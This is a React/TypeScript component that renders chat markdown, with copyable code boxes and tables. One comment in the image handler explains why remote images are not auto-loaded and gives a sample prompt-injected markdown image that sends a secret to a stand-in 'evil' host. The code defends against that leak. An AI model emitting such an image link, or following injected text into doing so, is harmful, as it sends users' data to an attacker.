import { createContext, memo, useContext, useRef, type ComponentProps } from 'react'
import ReactMarkdown, { type Components, type ExtraProps } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { cn } from '@/lib/utils'
import { WithCopy } from './copy-action'
import { folds, plainHtml } from './copying'

/** The text as it was written, for a table to find itself in. */
const Source = createContext('')

type Node = NonNullable<ExtraProps['node']>
const textOf = (n: Node | Node['children'][number]): string => ('value' in n ? n.value : 'children' in n ? n.children.map(textOf).join('') : '')

function Box({ node, children }: ComponentProps<'pre'> & ExtraProps) {
  const text = node ? textOf(node).replace(/\n$/, '') : ''
  const code = node?.children[0]
  const classes = code?.type === 'element' && Array.isArray(code.properties.className) ? code.properties.className.map(String) : []
  const language = classes.find((c) => c.startsWith('language-'))?.slice('language-'.length)
  return (
    <WithCopy label="Copy" what={() => ({ text })} className="mt-3">
      <pre
        className={cn(
          'overflow-x-auto rounded-lg border bg-surface-2 p-3 font-mono text-xs leading-relaxed pointer-coarse:pr-10',
          // a box without a language would look like code in a sentence
          '[&>code]:bg-transparent [&>code]:p-0 [&>code]:text-xs',
          folds(language, text) && 'whitespace-pre-wrap wrap-anywhere',
        )}
      >
        {children}
      </pre>
    </WithCopy>
  )
}

function Table({ node, children }: ComponentProps<'table'> & ExtraProps) {
  const source = useContext(Source)
  const table = useRef<HTMLTableElement>(null)
  const what = () => ({ text: source.slice(node?.position?.start.offset, node?.position?.end.offset), html: table.current ? plainHtml(table.current) : undefined })
  return (
    <WithCopy label="Copy table" what={what} onCorner className="mt-3">
      <div className="overflow-x-auto">
        <table ref={table} className="w-full border-collapse text-sm [&_td]:border [&_td]:px-2 [&_td]:py-1 [&_th]:border [&_th]:px-2 [&_th]:py-1 [&_th]:text-left">
          {children}
        </table>
      </div>
    </WithCopy>
  )
}

const components: Components = {
  p: ({ children }) => <p className="leading-relaxed [&:not(:first-child)]:mt-3">{children}</p>,
  a: ({ children, href }) => (
    <a href={href} target="_blank" rel="noreferrer" className="text-brand underline underline-offset-2">
      {children}
    </a>
  ),
  ul: ({ children }) => <ul className="mt-2 list-disc space-y-1 pl-5">{children}</ul>,
  ol: ({ children }) => <ol className="mt-2 list-decimal space-y-1 pl-5">{children}</ol>,
  h1: ({ children }) => <h3 className="mt-4 text-base font-semibold">{children}</h3>,
  h2: ({ children }) => <h3 className="mt-4 text-base font-semibold">{children}</h3>,
  h3: ({ children }) => <h4 className="mt-3 font-semibold">{children}</h4>,
  code: ({ children, className }) =>
    className ? <code className={`${className} font-mono text-xs`}>{children}</code> : <code className="rounded bg-surface-2 px-1 py-0.5 font-mono text-[0.85em]">{children}</code>,
  pre: Box,
  table: Table,
  // Never auto-load remote images: a prompt-injected ![](https://evil/?d=secret) would leak data.
  img: ({ src, alt }) => (
    <a href={typeof src === 'string' ? src : undefined} target="_blank" rel="noreferrer" className="text-brand underline underline-offset-2">
      [image: {alt || 'link'}]
    </a>
  ),
  blockquote: ({ children }) => <blockquote className="mt-3 border-l-2 pl-3 text-muted-foreground">{children}</blockquote>,
}

/** Drawn again only when the text changes: that is most of the work in a long chat. */
export const Markdown = memo(function Markdown({ text }: { text: string }) {
  return (
    <div className="text-sm">
      <Source value={text}>
        <ReactMarkdown remarkPlugins={[remarkGfm]} components={components}>
          {text}
        </ReactMarkdown>
      </Source>
    </div>
  )
})
